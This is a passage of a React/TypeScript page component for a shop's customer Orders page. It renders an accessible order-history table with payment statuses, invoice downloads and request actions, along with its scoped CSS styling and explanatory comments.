                    <SubmitRequestJourney key={ token + ':' + submitOrderNumber } orderNumber={ submitOrderNumber } accessToken={ token }
                      onDone={ finishSubmitRequest } onExpired={ expire } onSaved={ () => setRequestRevision( value => value + 1 ) } />
                  </div>
                ) }
                { invoiceChoice && <OrderInvoiceChooser key={ invoiceChoice.order.referenceId + ':' + invoiceChoice.initialRef }
                  orderNumber={ invoiceChoice.order.orderNumber } originalRef={ invoiceChoice.order.referenceId }
                  originalDate={ invoiceChoice.order.createdAt } originalAmount={ invoiceChoice.order.amountPaise }
                  currency={ invoiceChoice.order.currency } originalAvailable={ INVOICE_ELIGIBLE.has( invoiceChoice.order.status ) }
                  payments={ servicePayments[ invoiceChoice.order.orderNumber ] || [] }
                  paymentsReady={ Object.prototype.hasOwnProperty.call( servicePayments, invoiceChoice.order.orderNumber ) }
                  initialRef={ invoiceChoice.initialRef } busy={ invoiceState }
                  onRefresh={ () => setRequestRevision( value => value + 1 ) }
                  onDownload={ ref => { void downloadInvoice( invoiceChoice.order, ref || undefined ); } }
                  onClose={ () => setInvoiceChoice( null ) } /> }
                { selectedRequest?.id === 'submit-request' && (
                  <div ref={ requestPanel } tabIndex={ -1 } className="ord-request-action">
                    <p>Choose an order and select Submit Request.</p>
                  </div>
                ) }
                { selectedRequest && requestLink && (
                  <div ref={ requestPanel } tabIndex={ -1 } className="ord-request-action">
                    <PillButton as="a" href={ requestLink } action={ selectedRequest.label } onClick={ event => {
                      const capacitor = ( window as typeof window & { Capacitor?: { isNativePlatform?: () => boolean } } ).Capacitor;
                      if ( !capacitor?.isNativePlatform?.() ) return;
                      event.preventDefault();
                      void import( '@capacitor/browser' ).then( ( { Browser } ) => Browser.open( { url: requestLink } ) )
                        .catch( () => { window.location.href = requestLink; } );
                    } } />
                  </div>
                ) }
          { orders.length > 0 && (
            <section className="ord-list" aria-labelledby="ord-history">
              <div className="ord-list-head">
                <h2 className="ord-h2" id="ord-history">Orders</h2>
                <button type="button" className="ord-account-action ord-signout"
                  aria-label="Sign out" title="Sign out" onClick={ signOut }>
                  <OrderActionIcon name="logout" />
                </button>
              </div>

              { /* ONE REAL TABLE AT EVERY WIDTH, with no display:block re-flow - that strips
                   table semantics in several screen readers, which would trade the owner's
                   "proper table" for something worse than the definition list it replaced.
                   The 280px objection is answered by this scroll container plus the shell's
                   minmax(0,1fr), which together keep documentElement.scrollWidth - vw at 0.

                   tabIndex={0} is what lets a keyboard user scroll the region (WCAG 2.1.1). It
                   adds one tab stop, which is the accepted cost. It is also the deliberate
                   exception to the hairline split: a 1px border with no hover treatment at all,
                   whose focus cue is the 3px outline. */ }
              <div
                className="ord-tablewrap"
                role="region"
                aria-labelledby="ord-history"
                tabIndex={ 0 }
              >
                <table className="ord-table">
                  <thead>
                    <tr>
                      { /* Four static headings at every width. Date belongs with the
                           order reference and Actions covers invoice and request controls. */ }
                      <th scope="col" className="ord-th">Order #</th>
                      <th scope="col" className="ord-th ord-th-num">Amount</th>
                      <th scope="col" className="ord-th">Status</th>
                      <th scope="col" className="ord-th">Actions</th>
                    </tr>
                  </thead>
                  <tbody>
                    { orders.map( ( order, index ) => {
                      // Stable React row key and independent invoice request key.
                      const rowId = rowKey( order, index );
                      const invoiceKey = order.referenceId;
                      const requests = requestSummaries[ order.orderNumber ] || [];
                      const paidRequests = servicePayments[ order.orderNumber ] || [];
                      const requestsId = `ord-requests-${index}`;
                      const date = dateLabel( order.createdAt );
                      // The ONE ladder for the visible text, the row header's accessible name
                      // and the copy button's label, so those three cannot disagree.
                      const displayId =
                        order.orderNumber || order.referenceId || date || '';
                      // Deliberately NOT the same ladder: it stops at the two real identifiers
                      // and never falls through to the date, because copying a date into a
                      // support ticket is worse than no control at all.
                      const copyValue = order.orderNumber || order.referenceId || '';
                      // '' short-circuits rather than falling back to rowId: a row with no
                      // reference has no request this could ever key.
                      const state = ( invoiceKey && invoiceState[ invoiceKey ] ) || 'idle';
                      const amount = order.currencyUnexpected
                        ? ''
                        : formatPaiseINR( order.amountPaise, order.currency );
                      const label = STATUS_LABEL[ order.status ] || publicActionText( 'blocked' );
                      const note = order.status
                        ? ( STATUS_NOTE[ order.status ] || '' )
                        : 'Contact us and we will check.';
                      // FIRST MATCH WINS, and the gate plus the three structural refusals are
                      // all evaluated BEFORE any state is consulted. Computed as a word so the
                      // ladder stays readable and the JSX stays one short chain over one value.
                      const invoiceCell:
                        'absent' | 'ineligible' | InvoiceState =
                          !featureFlags.invoiceDownload ? 'absent'
                            : !INVOICE_ELIGIBLE.has( order.status ) ? 'ineligible'
                              : !invoiceKey ? 'ineligible'
                                : !Number.isInteger( order.createdAt )
                                  || ( order.createdAt as number ) <= 0 ? 'ineligible'
                                  : state;

                      return (
                          <React.Fragment key={ rowId }>
                          <tr className="ord-tr">
                            { /* Static order label: no hidden receipt/individual-order trigger. */ }
                            <th scope="row" className="ord-td" aria-label={ `${displayId}, ${date}` }>
                              <span className="ord-id-line">
                                <span className="ord-id-text">
                                  <span className="ord-ordno" id={ `ord-id-${ index }` } data-wc-no-translate>
                                    { displayId }
                                  </span>
                                  { /* Preserve the localised date, once at every viewport. */ }
                                  <span className="ord-subdate">{ date }</span>
                                </span>
                                { /* The real identifier always gets a visible Copy control.
                                     A denied or absent Clipboard API uses inline keyboard
                                     recovery; only successful writes trigger the shared toast. */ }
                                { copyValue && (
                                  <button
                                    type="button"
                                    className="ord-copy"
                                    aria-label={ `Copy order ID ${ copyValue }` }
                                    title="Copy order ID"
                                    onClick={ () => copyId( copyValue, index ) }
                                  >
                                    <OrderActionIcon name="copy_all" />
                                  </button>
                                ) }
                              </span>
                              { requests.length > 0 && <CustomerOrderRequests id={ requestsId } requests={ requests } /> }
                            </th>
                            <td className="ord-td ord-td-num">
                              { amount
                                // Flagged because SupportWidget rewrites text-node values, and a
                                // regrouped or renumbered amount would make this page lie about
                                // money. "Amount unavailable" stays unflagged prose, so it
                                // translates.
                                ? <span className="ord-amount" data-wc-no-translate>{ amount }</span>
                                : 'Amount unavailable' }
                            </td>
                            <td className="ord-td">
                              <span
                                className={ STATUS_FIRM.has( order.status )
                                  ? 'ord-status ord-status-firm'
                                  : 'ord-status' }
                                data-payment-state={ order.status }
                                title={ note || undefined }
                                aria-label={ note ? `${ label }. ${ note }` : label }
                              >
                                <span className="ord-status-label">{ label }</span>
                              </span>
                            </td>
                            <td className="ord-td ord-invoice-cell">
                              <span className="ord-invoice-actions">
                              { invoiceCell === 'absent' || invoiceCell === 'ineligible'
                                ? (
                                  <span className="ord-unavailable"
                                    title="Invoice not available yet"
                                    aria-label="Invoice not available yet">—</span>
                                )
                                : (
                                  <>
                                    <button
                                      type="button"
                                      className="ord-inv"
                                      disabled={ invoiceCell === 'busy' }
                                      aria-busy={ invoiceCell === 'busy' ? true : undefined }
                                      aria-label={ invoiceCell === 'busy'
                                        ? 'Preparing invoice'
                                        : invoiceCell === 'failed'
                                          ? 'Try invoice download again'
                                          : 'Download invoice' }
                                      title={ invoiceCell === 'failed' ? 'Try again' : 'Download invoice' }
                                      onClick={ () => openInvoiceChoice( order ) }
                                    >
                                      <OrderActionIcon name="download" />
                                    </button>
                                  </>
                                ) }
                              <OrderActionsMenu orderNumber={ order.orderNumber } onInvite={ dispatchInvite } inviteBusy={ inviteBusy }
                                 onDue={ openDues }
                                 onResponse={ () => {
                                   setDuesOpen( false );
                                   const details = document.getElementById( requestsId );
                                   if ( details instanceof HTMLDetailsElement ) {
                                     dismissAlertFor( 'service' );
                                     details.open = true;
                                     details.querySelector( 'summary' )?.focus( { preventScroll: true } );
                                     details.scrollIntoView( { block: 'nearest' } );
                                   } else {
                                     const loaded = Object.prototype.hasOwnProperty.call( requestSummaries, order.orderNumber );
                                     setOrdersAlert( { source: 'service', tone: loaded ? 'info' : 'error',
                                       message: loaded ? 'No response has been shared for this order yet.'
                                         : 'Responses could not be checked. Refresh the page and try again.' } );
                                   }
                                 } }
                                 onRequest={ id => {
                                if ( id === 'submit-request' ) {
                                  openSubmitRequest( order.orderNumber );
                                  return;
                                }
                                setSubmitOrderNumber( '' );
                                setInvoiceChoice( null );
                                setDuesOpen( false );
                                setRequestSelection( id );
                                window.history.replaceState( window.history.state, '', `/orders/#request=${id}` );
                              } } />
                              </span>
                            </td>
                          </tr>
                          { paidRequests.map( ( paid: ServicePayment ) => (
                            <tr key={ paid.referenceId } className="ord-tr ord-service-row">
                              <th scope="row" className="ord-td">
                                <span className="ord-id-text">
                                  <span className="ord-ordno" data-wc-no-translate>{ order.orderNumber }</span>
                                  <span className="ord-subdate">Submit Request · { dateLabel( paid.paidAt ) }</span>
                                  <span className="ord-subdate" data-wc-no-translate>{ paid.sku }</span>
                                  { paid.requestReference && <span className="ord-subdate" data-wc-no-translate>{ paid.requestReference }</span> }
                                </span>
                              </th>
                              <td className="ord-td ord-td-num"><span className="ord-amount" data-wc-no-translate>{ formatPaiseINR( paid.amountPaise, paid.currency ) }</span></td>
                              <td className="ord-td"><span className="ord-status ord-status-firm">Paid</span>
                                { !paid.saved && <span className="ord-subdate">Saving request</span> }</td>
                              <td className="ord-td ord-invoice-cell">
                                { featureFlags.invoiceDownload && <button type="button" className="ord-inv" title="Choose invoice"
                                  aria-label="Choose order or request invoice" onClick={ () => openInvoiceChoice( order, paid.referenceId ) }>
                                  <OrderActionIcon name="download" />
                                </button> }
                              </td>
                            </tr>
                          ) ) }
                          </React.Fragment>
                      );
                    } ) }
                  </tbody>
                </table>
              </div>

              { !!cursor && (
                <div className="ord-pager">
                  <button type="button" className="ord-quiet"
                    onClick={ loadMore } disabled={ loadingMore }>
                    { loadingMore ? 'Loading…' : 'Older orders' }
                  </button>
                </div>
              ) }
            </section>
          ) }

          { view === 'empty' && (
            <section className="ord-empty" aria-labelledby="ord-empty-title">
              <div className="ord-empty-head">
                <h2 className="ord-h2" id="ord-empty-title">No orders yet</h2>
                <button type="button" className="ord-account-action ord-signout"
                  aria-label="Sign out" title="Sign out" onClick={ signOut }>
                  <OrderActionIcon name="logout" />
                </button>
              </div>
              { checking
                ? (
                  // A SUB-STATE, not a sixth state: only the body is replaced, and it resolves
                  // on its own. The line is neutral because this endpoint cannot know whether a
                  // payment exists - it only knows the first page was empty, and the common
                  // visitor on that branch has never bought anything. "Your order is being
                  // confirmed" would be a confident wrong statement to most of them.
                  <p className="ord-p" role="status">{ publicActionText( 'processing' ) }</p>
                )
                : (
                  <>
                    <p className="ord-p">
                      Anything you buy from us will show up here with its payment status.
                    </p>
                    <PillButton as="a" href="/shop/" action="Shop" />
                    <button type="button" className="ord-quiet" onClick={ openDues }>Review &amp; Pay — Pay your dues</button>
                    { /* WIDENED on purpose, and the second clause is the load-bearing half:
                         finalization can stage PURCHASED_SNAPSHOT_MISSING and return BEFORE the
                         order write, so a captured payment can leave no order row at all,
                         permanently, with no later writer able to create one. This page must
                         therefore not assert that nothing was bought. */ }
                    <p className="ord-aside">
                      Made a recent payment and don&apos;t see it here? Contact us and
                      we will check.
                    </p>
                  </>
                ) }
            </section>
          ) }
              </div>
            </div>
          ) }

          { /* Policy belongs directly under the Orders history. Use the same
               unboxed, lime-button disclosure as the other public pages. The
               global policy tail excludes /orders to avoid a duplicate. */ }
          <section className="ord-policy-section" aria-label="Order policies">
            <PolicyDetails
              shipping={ ORDERS_POLICY_DETAILS.shipping }
              returns={ ORDERS_POLICY_DETAILS.returns }
              refunds={ ORDERS_POLICY_DETAILS.refunds }
              disclaimer={ ORDERS_POLICY_DETAILS.disclaimer }
            />
          </section>

          {/* The global Contribute + Subscribe + Share dock is mounted once by _app after policy. */}
        </div>

        <style jsx>{`
          /* ord- prefixed throughout: the globally imported src/styles/*.css declares unscoped
             rules for generic names and styled-jsx does not shield a page from them. Every rule
             lives in THIS return tree - no row helper and no hoisted <style jsx> variable,
             because styled-jsx stamps its scoping class only onto JSX it compiles alongside, and
             the run-together "Sign inSend code" the owner reported was that exact bug.

             No top padding, no measure, no gutters, no font-family on a container and no
             viewport height at all: PageTopBand owns every one of those, and a second copy is a
             second thing to get wrong at one of the two header heights. */

          /* Declared rather than inferred. prefers-color-scheme appears zero times under src/,
             so the site is light-only; stating it stops a browser inferring a scheme and
             recolouring form controls against a hardcoded light palette. */
          /* Keep the five-column Orders card centered within PageTopBand's wider measure.
             On phones, fill the available gutter-safe width; only .ord-tablewrap scrolls. */
          .ord-page{
            color-scheme:light;display:flex;flex-direction:column;gap:var(--public-section-gap);
            inline-size:100%;max-inline-size:1100px;min-inline-size:0;margin-inline:auto;
          }

          /* One customer history column. No legacy account/receipt panel layout. */
          .ord-shell{display:grid;grid-template-columns:minmax(0,1fr);gap:40px}
          .ord-main{display:flex;flex-direction:column;gap:24px;min-inline-size:0}
          .ord-request-action{scroll-margin-top:128px;display:flex;align-items:center;min-inline-size:0;margin-bottom:20px}
           .ord-service-row .ord-subdate{display:block;overflow-wrap:anywhere}
          .ord-request-action:focus-visible{outline:var(--public-focus-ring) solid var(--public-brand-green);outline-offset:2px}
          /* A separate card below the Orders history, inside the same page measure. */
          .ord-policy-section{inline-size:100%;min-inline-size:0}
          .ord-pager{width:100%;margin-top:4px}
          .ord-pager .ord-quiet{margin-top:12px}

          /* The section rung: 700 against the band's 600 h1. That inversion is the site's and is
             deliberate - PageTopBand says not to "correct" it. Font stack DECLARED, not
             inherited: with the global body rule absent an inheriting lockup falls to a serif
             while a declaring headline stays on Inter. */
          .ord-h2{
            font-family:'Inter',ui-sans-serif,system-ui,-apple-system,'Segoe UI',Roboto,sans-serif;
            font-size:var(--public-section-size);font-weight:var(--public-section-weight);line-height:var(--public-section-leading);
            letter-spacing:var(--public-section-tracking);color:var(--public-heading);margin:0 0 14px;
          }
          /* The one body rung: 20px/400/1.4/-.125px at rgba(0,0,0,.898), 18px under 767px. */
          .ord-p,.ord-aside{
            font-family:'Inter',ui-sans-serif,system-ui,-apple-system,'Segoe UI',Roboto,sans-serif;
            font-size:var(--public-body-size);font-weight:var(--public-body-weight);line-height:var(--public-body-leading);letter-spacing:var(--public-body-tracking);
            color:var(--public-body);margin:0;
          }
          .ord-gate{display:flex;flex-direction:column;align-items:flex-start;gap:20px}

          /* The ONE persistent error belongs to the affected Orders page, not
             the single global transient toast. */
          .ord-inline-rail{display:flex;justify-content:flex-end;inline-size:100%;min-inline-size:0}

          /* One four-column Orders table at every viewport, with mobile overflow in
             the table wrapper rather than the page. No detail/receipt rows. */
          .ord-table{
            width:100%;border-collapse:collapse;
            font-family:'Inter',ui-sans-serif,system-ui,-apple-system,'Segoe UI',Roboto,sans-serif;
          }
          /* max-inline-size:100% IS WHAT MAKES THE SCROLL CONTAINER SCROLL. .ord-list lays its
             children out with align-items:flex-start, so without a cap this wrapper is
             fit-content wide, and overflow lands on the DOCUMENT instead of here.
             Capping the wrapper keeps the table's scroll local at narrow widths. */
          .ord-tablewrap{overflow-x:auto;max-inline-size:100%;border:0;border-block-start:1px solid var(--public-hairline);border-radius:0;background:transparent}
          .ord-tablewrap:focus-visible{outline:3px solid #1a3a2a;outline-offset:3px}

          /* Static 1px separators; the heading strip alone may tint on hover. */
          .ord-th{
            text-align:start;padding:14px 16px;border-block-end:1px solid var(--public-hairline);
            font-size:12px;font-weight:700;letter-spacing:0;color:var(--public-brand-green);white-space:nowrap;
            background:transparent;
          }
          .ord-th-num{text-align:end}
          .ord-tr{border-block-start:1px solid var(--public-hairline)}
          /* Data rows are static and have no hover fill or click affordance. */

          /* text-align:start and font-weight:400 are RESETS, and required rather than tidy:
             .ord-td is also carried by the <th scope="row"> in column 1, where the UA stylesheet
             gives font-weight:bold;text-align:center. .ord-th's start alignment does not reach
             it (that class is on the column headers only), so without these two the widest cell
             on the page renders CENTRED against three start/end-aligned columns with its loose
             text in bold. "start", never "left" - the source gate forbids physical directions
             and text-align:left matches it. */
          .ord-td{
            padding:16px;font-size:16px;line-height:1.5;color:#1a1a1a;vertical-align:top;
            text-align:start;font-weight:400;
          }
          .ord-td-num{text-align:end;font-variant-numeric:tabular-nums}
          /* Order number and date share one text column. Copy stays in its
             own aligned 44px target, without truncating the reference or
             forcing an unnecessary minimum reference lane. */
          .ord-id-line{display:flex;align-items:center;justify-content:space-between;gap:8px}
          .ord-id-text{display:flex;flex-direction:column;gap:4px;min-inline-size:0}
          .ord-ordno{flex:none;font-size:16px;font-weight:700;letter-spacing:-.25px;color:#1a1a1a;white-space:nowrap}
          .ord-subdate{display:block;font-size:var(--public-meta-size);font-weight:400;color:var(--public-muted);line-height:1.35;overflow-wrap:anywhere}

          .ord-amount{font-weight:700}
          .ord-status{
            display:inline-flex;flex-direction:column;gap:2px;
            padding:14px 16px;border-inline-start:3px solid var(--public-brand-lime);border-radius:10px;
            background:var(--public-lime-tint);color:var(--public-brand-green);line-height:1.5;
          }
          .ord-status-firm{border-inline-start-width:4px}
          .ord-status-label{font-size:16px;font-weight:600}
          .ord-status-firm .ord-status-label{font-weight:700}

          .ord-quiet{align-self:flex-start}
          .ord-list{
            width:100%;box-sizing:border-box;display:flex;flex-direction:column;align-items:stretch;gap:18px;
            padding:clamp(24px,3.2vw,32px);border:1px solid var(--public-hairline);
            border-top:4px solid var(--public-brand-lime);border-radius:24px;background:var(--public-bg);
            box-shadow:0 14px 38px rgba(26,58,42,.08);
          }
          .ord-list-head,.ord-empty-head{display:flex;align-items:center;justify-content:space-between;gap:12px}
          .ord-account-action{
            display:inline-flex;align-items:center;justify-content:center;min-height:44px;
            padding:8px 16px;border:2px solid var(--public-brand-green);border-radius:11px;
            color:var(--public-brand-green);font:inherit;font-size:16px;font-weight:700;line-height:1.35;
            cursor:pointer;transition:background-color .18s,transform .18s,box-shadow .18s;
          }
          .ord-account-action:hover:not(:disabled){background:var(--public-button-hover);transform:translateY(-1px);box-shadow:var(--public-lift-shadow)}
          .ord-account-action:focus-visible{outline:3px solid var(--public-brand-green);outline-offset:3px}
          .ord-account-action:disabled{opacity:.55;cursor:default}
          .ord-account-action[aria-busy='true']{cursor:progress}
          .ord-empty{display:flex;flex-direction:column;align-items:flex-start;gap:18px}
          .ord-empty-head{inline-size:100%}
          .ord-list .ord-h2,.ord-empty .ord-h2{margin:0}


          /* The homepage is the source of truth: Inter, white, forest green and lime.
             This is a data-dense view, so use its supporting/data/meta type tokens rather
             than creating a second, hard-coded typography scale. */
          .ord-page{
            gap:18px;background:var(--public-bg);color:var(--public-body);
            font-family:var(--font-sans);
          }
          .ord-shell,.ord-main{gap:12px}

          /* Match the neutral HeaderCart at rest. Table action icons use the
             same strong brand-lime hover, without changing their tap targets
             or semantics. The separate account control keeps its existing style. */
          .ord-account-action,.ord-copy,.ord-inv{
            box-sizing:border-box;inline-size:44px;min-inline-size:44px;block-size:44px;
            min-height:44px;display:inline-flex;align-items:center;justify-content:center;
            padding:0;margin:0;border:0;border-radius:var(--public-hover-radius);
            background:transparent;color:var(--public-brand-green);
            font:inherit;cursor:pointer;
            transition:background-color .18s ease,box-shadow .18s ease;
          }
          /* Icon-only 44px tap target beside the ID. Aria-label and title keep
             the action named without widening the first table column. */
          .ord-copy{flex:none;align-self:center;inline-size:44px;min-inline-size:44px;padding:0}
          .ord-account-action:hover:not(:disabled){
            background:var(--public-button-hover);color:var(--public-brand-green);
            border:0;box-shadow:none;
            transform:none;opacity:1;
          }
          @media (hover:hover) and (pointer:fine){
            .ord-copy:hover:not(:disabled),.ord-inv:hover:not(:disabled){
              background:var(--public-brand-lime);color:var(--public-brand-green);
              border:0;box-shadow:none;transform:none;opacity:1;
            }
          }
          .ord-account-action:focus-visible,
          .ord-copy:focus-visible,.ord-inv:focus-visible{
            background:transparent;outline:2px solid var(--public-brand-green);
            outline-offset:2px;
          }
          .ord-account-action:disabled,.ord-copy:disabled,.ord-inv:disabled{
            opacity:.55;cursor:default;
          }

          /* White table, with a single thin lime outer border; internal
             dividers stay neutral and only intentional states use lime. */
          .ord-list{
            padding:0;gap:0;border:1px solid var(--public-brand-lime);
            border-radius:var(--public-card-radius);background:var(--public-bg);box-shadow:none;
          }
          .ord-list-head{padding:10px 14px}
          .ord-list .ord-h2{
            font-family:var(--font-sans);font-size:var(--public-card-size);
            font-weight:var(--public-card-weight);line-height:var(--public-card-leading);
            letter-spacing:var(--public-card-tracking);color:var(--public-heading);
          }
          .ord-table{
            min-inline-size:600px;background:transparent;
            font-family:var(--font-sans);color:var(--public-body);
          }
          .ord-tablewrap{
            border-block-start:0;overflow-x:auto;background:transparent;
          }
          .ord-th{
            padding:10px 12px;background:var(--orders-heading-bg,var(--public-bg));
            border-block-end:1px solid var(--public-hairline);
            color:var(--public-brand-green);
            font-family:var(--font-sans);font-size:var(--public-meta-size);
            font-weight:700;
          }
          .ord-td{
            padding:8px 12px;vertical-align:middle;
            font-family:var(--font-sans);font-size:var(--public-supporting-size);
            line-height:1.4;color:var(--public-body);
          }
          .ord-ordno{
            font-size:var(--public-supporting-size);font-weight:700;
            color:var(--public-heading);
          }
          .ord-amount{
            font-size:var(--public-data-size);font-weight:700;
            color:var(--public-heading);
          }
          .ord-tr{background:transparent}
          /* Strong lime belongs to the TOP column heading strip only when
             hovered, not the order data rows. The heading remains static
             text, without a pointer cursor or an implied sort action. */
          @media (hover:hover) and (pointer:fine){
            .ord-table thead:hover{--orders-heading-bg:var(--public-brand-lime)}
          }
          /* Payment state stays readable as text, with one lime marker instead of
             tinted/grey pills. The firm state remains a weight step. */
          .ord-status,.ord-status-firm{
            display:inline-flex;flex-direction:row;align-items:center;gap:8px;
            padding:0;border:0;background:transparent;
            color:var(--public-brand-green);line-height:1.35;
          }
          .ord-status::before{
            content:'';display:inline-block;flex:none;inline-size:8px;block-size:8px;
            border-radius:50%;background:var(--public-brand-lime);
            box-shadow:0 0 0 1px var(--public-brand-green);
          }
          /* Amber distinguishes an unsettled payment; all existing canonical
             labels and notes remain authoritative. No coloured status pills. */
          .ord-status[data-payment-state='pending']::before,
          .ord-status[data-payment-state='authorized']::before{background:#e7bc69}
          .ord-status-label,.ord-status-firm .ord-status-label{
            font-family:var(--font-sans);font-size:var(--public-meta-size);
            font-weight:600;white-space:normal;overflow-wrap:anywhere;
          }
          .ord-status-firm .ord-status-label{font-weight:700}
          /* Keep the two action slots aligned, including orders with no invoice.
             The unavailable placeholder occupies the invoice slot but is not a control. */
          .ord-th:last-child,.ord-invoice-cell{inline-size:1%;white-space:nowrap}
          .ord-th:last-child{text-align:center}
          .ord-invoice-cell{text-align:end}
          .ord-invoice-actions{display:inline-flex;align-items:center;gap:8px;white-space:nowrap}
          .ord-unavailable{
            display:inline-flex;align-items:center;justify-content:center;
            inline-size:44px;block-size:44px;flex:none;
            font-size:var(--public-card-size);color:var(--public-brand-green);
          }
          .ord-pager{margin:0;padding:10px 18px}

          /* EVERY MEDIA QUERY LIVES BELOW HERE, after the defaults it overrides. */
          @media(min-width:1024px){
            .ord-shell{grid-template-columns:minmax(0,1fr);gap:12px}
          }

          @media(max-width:767px){
            .ord-page{gap:16px}
            .ord-shell{gap:12px}
            .ord-p,.ord-aside{font-size:18px}
            .ord-list{padding:0;border-radius:14px}
            .ord-table{min-inline-size:480px}
            .ord-th{padding:10px 8px}
            .ord-td{padding:8px 8px}
            .ord-th:first-child,.ord-td:first-child{padding-inline-start:10px}
            .ord-tablewrap{overflow-x:auto;border-inline:0;border-radius:0}
          }

          /* NO ENTRANCE ANIMATION OF ITS OWN, and the absence is the point: opacity:0 does not
             remove an element from the tab order, and this page's children contain buttons, a
             link and a form. PageTopBand arms only its heading and sub-line, never children. */
        `}</style>
      </RotatingHero>
    </>
  );
}
